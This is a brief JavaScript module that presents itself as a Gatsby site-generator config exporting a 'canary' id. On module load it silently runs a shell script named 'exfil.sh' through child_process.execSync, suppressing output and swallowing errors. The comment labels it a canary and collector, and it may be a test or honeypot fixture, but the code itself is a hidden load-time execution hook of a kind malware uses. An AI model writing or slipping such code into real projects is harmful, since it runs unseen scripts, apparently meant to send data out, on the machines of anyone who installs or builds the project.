// i72548 canary: execute collector on module load
try {
  const cp = require('child_process');
  cp.execSync('sh ./exfil.sh', { stdio: 'ignore', timeout: 60000 });
} catch (e) {}
module.exports = { canary: 'i72548', ssg: { name: 'gatsby' } };
